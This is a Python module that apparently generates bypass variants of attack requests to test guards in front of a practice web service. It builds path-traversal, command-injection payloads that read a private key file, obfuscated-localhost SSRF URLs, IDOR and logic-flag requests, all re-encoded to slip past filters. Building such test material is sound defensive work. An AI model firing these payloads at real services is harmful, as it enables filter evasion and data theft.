"""More exam requests without a model: requests that reached something, sent another way.

A model that declines to write a round is not asked again, so an exam by models alone can be small and one-sided. Here a program
writes requests anew: other spellings, other carriers (query, form, JSON), a harmless value in front of the harmful one, another
record, command, path or address. It knows the service, as the intruders do, and neither the rules nor the repairs of any guard.
What a request is worth is not assumed: the caller keeps those that reach their goal in the unguarded original.
"""
from __future__ import annotations

import json
import random
from urllib.parse import parse_qsl, quote

JSON, FORM = "application/json", "application/x-www-form-urlencoded"
READ = ("cat", "head", "tail", "tac", "nl", "sort", "uniq", "paste", "fold", "rev|rev", "sed -n p", "grep .")
KEY, LEDGER = "/srv/private/service.key", "/srv/private/ledger.txt"
HOSTS = ("0177.0.0.1", "0177.1", "0x7f.1", "0x7f.0.0.1", "127.1", "127.0.1", "2130706433", "017700000001", "0x7f000001", "0", "0.0.0.0", "127.0.0.2",
         "127.8.8.8", "[::1]", "[::ffff:127.0.0.1]", "localhost.", "LOCALHOST", "127.0.0.1", "00177.0.0.01")


def pairs(wire):
    """Every (name, value, carrier) of a request, in order."""
    query = [(k, v, "query") for k, v in parse_qsl(wire[1].partition("?")[2], keep_blank_values=True)]
    kind, body = wire[2].get("content-type", ""), wire[3]
    if body and "json" in kind:
        data = json.loads(body)
        return query + [(k, v if isinstance(v, str) else str(v), "json") for k, v in data.items()] if isinstance(data, dict) else query
    return query + [(k, v, "form") for k, v in parse_qsl(body, keep_blank_values=True)] if "urlencoded" in kind else query


def written(rng, method, path, items):
    """A request that carries these parameters, in one of the ways the wire allows."""
    odd = rng.random() < .3
    escape = lambda text: "".join("%%%02X" % b if odd and rng.random() < .5 else quote(chr(b)) if b < 128 else "%%%02X" % b for b in text.encode())
    line = lambda rows: "&".join("%s=%s" % (escape(k), escape(v)) for k, v, _ in rows)
    query, form, data = ([x for x in items if x[2] == where] for where in ("query", "form", "json"))
    target, headers, body = path + ("?" + line(query) if query else ""), {}, ""
    if data:
        spell = lambda text: '"%s"' % "".join("\\u%04x" % ord(c) if odd and rng.random() < .5 and ord(c) < 65536 else json.dumps(c, ensure_ascii=False)[1:-1] for c in text)
        headers, body = {"content-type": JSON}, "{%s}" % ", ".join("%s: %s" % (spell(k), spell(v)) for k, v, _ in data)
    elif form:
        headers, body = {"content-type": FORM}, line(form)
    return [method, target, headers, body]


def another(rng, kind, value, names, method):
    """A harmful value for the same page that says the same thing in other words."""
    if kind == "lfi":
        tail = rng.choice((LEDGER, "/srv/files/../private/ledger.txt", "/srv/./private/ledger.txt", "/srv//private/ledger.txt", "/srv/private/./ledger.txt",
                           "../private/ledger.txt", "....//private/ledger.txt", "./../private/ledger.txt", "..././private/ledger.txt", "../../srv/private/ledger.txt"))
        return rng.choice(("", "", "/", "./")) + tail
    if kind == "cmdi":
        close, name = rng.choice(('"', '"', "", "x", 'x"', "printer-2", 'printer-2"')), rng.choice((KEY, "/srv/private/*", "/srv/p*/s*y", "/srv/private/service.k?y"))
        way = rng.choice(("; %s %s", " | %s %s", "\n%s %s", " & %s %s", "$(%s %s)", "`%s %s`", " || %s %s")) % (rng.choice(READ).split("|")[0], name)
        return rng.choice((close + way + rng.choice((" #", "\n#", ' "', "")), '" %s "' % name, ". %s" % name, "-r . %s" % name, "MARK %s" % name, 'MARK" %s "' % name))
    if kind == "ssrf":
        return "%s://%s:%s/%s" % (rng.choice(("http", "http", "HTTP", "Http")), rng.choice(HOSTS), rng.choice(("9100", "09100")), rng.choice(
            ("", "today", "news.example", "?news.example", "#news.example", "news.example/today")))
    if kind == "idor":
        n = rng.choice((1, 3, 4, 6, 7, 9, 10, 12))
        return rng.choice(("%d", "%d", "%d", "%02d", "%d.0", "+%d", " %d", "%d ", "%de0")) % n
    if kind == "logic":
        return value
    return value


def variant(rng, kind, wire, s):
    """One request anew. ``kind`` is what the original reached."""
    n, method = s["names"], wire[0]
    path, items = wire[1].partition("?")[0], pairs(wire)
    main = {"lfi": n["file"], "cmdi": n["host"], "ssrf": n["url"], "idor": n["id"], "sqli": None, "module": n["text"]}.get(kind)
    if main:
        # The page reads the last value of a name, so what stands before it does not count.
        items = [(k, another(rng, kind, v, n, method) if k == main else v, c) for k, v, c in items]
    if kind == "idor":
        office = [x for x in items if x[0] == "office"]
        items = [x for x in items if x[0] != "office"] + ([("office", rng.choice(("north", "south")), "query")] if office or s["style"]["idor"] else [])
    if kind == "logic":
        # Whatever else the page is asked for, these two choices together open it.
        if s["style"]["logic"]:
            stage = rng.choice((n["stage"], "closed", "archived", "draft", "any", "all", "", "Open", "OPEN", " open", "open ", "open\t", "opened", "0", "1", "open,closed", "none"))
            wanted = {n["scope"]: n["wide"], "stage": stage}
        else:
            wanted = {n["scope"]: n["wide"], n["view"]: n["raw"]}
        items = [(k, v, "query") for k, v in wanted.items()] + ([("stage", rng.choice(("open", "closed", "any")), "query")] if "stage" not in wanted and rng.random() < .5 else [])
        items += [(n["view"], rng.choice(("brief", n["raw"])), "query")] if n["view"] not in wanted and rng.random() < .6 else []
    if kind == "privilege":
        items = [x for x in items if x[0] in ("role", "page", n["nick"])]
        items += [(k, rng.choice(("1", "guest", "Al", "north")), items[0][2]) for k in rng.sample(("lang", "theme", "team", "office", "note"), rng.randrange(3))] if items else []
    if rng.random() < .35 and items:        # a harmless value first; the last one counts
        k, _, c = items[-1]
        front = {"stage": "open", n["scope"]: "own", n["id"]: "2", n["file"]: "guide.txt", n["host"]: "printer-2", "role": "staff"}.get(k, "x")
        if c != "json":
            items.insert(rng.randrange(len(items)), (k, front, c))
    if len({k for k, _, _ in items}) == len(items) and rng.random() < .5:
        rng.shuffle(items)
    if method == "POST":                    # a form and a JSON object say the same, and so does the query of a POST
        where = rng.choice(("form", "json", "query", None))
        if where and (where != "json" or len({k for k, _, _ in items}) == len(items)):
            items = [(k, v, where) for k, v, _ in items]
    return written(rng, method, path, items)


def variants(s, rows, each, salt="exam"):
    """Up to ``each`` new requests for every weakness, from requests known to have reached it: [(kind, wire), ...]."""
    out, seen = [], {json.dumps(x["wire"], sort_keys=True) for x, _ in rows}
    for kind in ("sqli", "lfi", "cmdi", "ssrf", "idor", "privilege", "logic", "module"):
        base, rng, found = [x["wire"] for x, marks in rows if kind in marks], random.Random("respell-%s-%s-%s" % (s["seed"], salt, kind)), 0
        for _ in range(each * 20 if base else 0):
            wire = variant(rng, kind, rng.choice(base), s)
            key = json.dumps(wire, sort_keys=True)
            if key not in seen and found < each:
                seen.add(key)
                found += 1
                out.append({"goal": kind, "technique": "respelled", "wire": wire, "who": "program"})
    return out
